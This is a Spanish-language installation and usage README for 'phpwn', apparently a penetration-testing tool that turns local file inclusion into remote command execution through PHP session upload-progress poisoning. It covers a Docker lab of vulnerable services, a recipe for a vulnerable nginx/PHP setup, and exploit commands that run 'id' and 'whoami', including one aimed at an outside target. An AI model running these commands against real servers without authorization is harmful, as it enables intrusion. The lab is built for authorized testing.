# Instalación

phpwn es un paquete de Python sin dependencias fuera de la biblioteca
estándar. Python 3.9 o posterior.

## Descargar

```bash
git clone https://github.com/notnomoro/phpwn.git
cd phpwn
python3 phpwn.py --version
```

## Instalar el comando

Con `pip install` queda `phpwn` en el PATH:

```bash
pip install .
phpwn --version
```

Para desarrollar, `pip install -e .` apunta al código sin copiarlo. Si
prefieres no instalar nada, `python3 phpwn.py` funciona igual.

## Comprobar el entorno

```bash
python3 -m unittest discover -s tests     # 68 pruebas, sin red externa
```

Las pruebas de HTTP y del proxy levantan servidores de la stdlib en
`127.0.0.1`, así que no tocan internet.

## Laboratorio

Necesitas Docker y `docker compose`:

```bash
scripts/lab-up.sh          # en Windows: scripts\lab-up.ps1
```

Quedan cinco servicios:

| Servicio | Puerto | Qué prueba |
|---|---|---|
| `lab` | 8181 | La cadena completa funciona de principio a fin |
| `cleanup-off` | 8182 | `session.upload_progress.cleanup = Off` |
| `request` | 8184 | Sink por cuerpo o cookie (`--where post`, `--where cookie`) |
| `no-lfi` | 8183 | Un router que ignora los parámetros; debe salir `no sink` |
| `hardened` | 8185 | `disable_functions` apaga la shell; solo entra `--php` |

```bash
python3 phpwn.py diagnose http://127.0.0.1:8181/
python3 phpwn.py exploit  http://127.0.0.1:8181/ -c 'id'
python3 phpwn.py exploit  http://127.0.0.1:8185/ --php 'echo 6*7;'
scripts/lab-down.sh       # en Windows: scripts\lab-down.ps1
```

## Sin Docker

`php -S` **no sirve**: su SAPI lee el cuerpo entero antes de ejecutar y no
escribe el progreso de subida, ni siquiera con `cleanup = Off`. La cadena
necesita un servidor que procese el multipart en streaming: Apache con
`mod_php` (XAMPP incluido) o FastCGI (nginx + php-cgi/FPM).

Con Apache + `mod_php` basta copiar `lab/index.php` al docroot, definir
`LAB_MODE=true` en el entorno (`SetEnv LAB_MODE true`) y dejar
`session.upload_progress.enabled = On` (valor por defecto).

Receta probada en Windows con PHP 8.6 NTS + nginx para Windows:

1. Descarga el zip de PHP y el de nginx y descomprime ambos.
2. `php.ini` mínimo:

   ```ini
   session.save_path = "C:/phpwn-sessions"
   session.upload_progress.cleanup = Off
   ```

3. Arranca el intérprete FastCGI con el guard del laboratorio:

   ```powershell
   $env:LAB_MODE='true'
   php-cgi.exe -b 127.0.0.1:9000 -c php.ini
   ```

4. nginx con el patrón habitual y **sin buffer de subida** (sin esta línea
   nginx lee el cuerpo entero y pasa lo mismo que con `php -S`):

   ```nginx
   location ~ \.php$ {
       fastcgi_pass 127.0.0.1:9000;
       fastcgi_request_buffering off;
       fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
       # ... QUERY_STRING, REQUEST_METHOD, CONTENT_TYPE, CONTENT_LENGTH,
       # HTTP_COOKIE, HTTP_USER_AGENT, REDIRECT_STATUS 200, etc.
   }
   ```

5. Apunta con `--save-path` (no hay phpinfo que leer en el lab):

   ```bash
   phpwn exploit http://127.0.0.1:8182/ --save-path C:/phpwn-sessions -c 'whoami'
   ```

Con `cleanup = Off` la ventana no hace falta: el fichero envenenado se queda
en disco y el barrido tardío lo ejecuta, incluso con un PHP monohilo.

## Primer objetivo

```bash
python3 phpwn.py diagnose https://objetivo/
```

- `confirmed` y `reactive`: hay algo que incluir, sigue con `exploit`.
- `none`: el router no lee ningún parámetro. Revisa [Límites](limites.md).

```bash
python3 phpwn.py exploit https://objetivo/ --lfi-param page -c 'id'
```

Cada ejecución crea `evidence/phpwn/<host>_<puerto>_<fecha>_<id>/` con las
peticiones, la huella, el resultado y un `summary.md` listo para el informe.
`--no-evidence` lo desactiva.
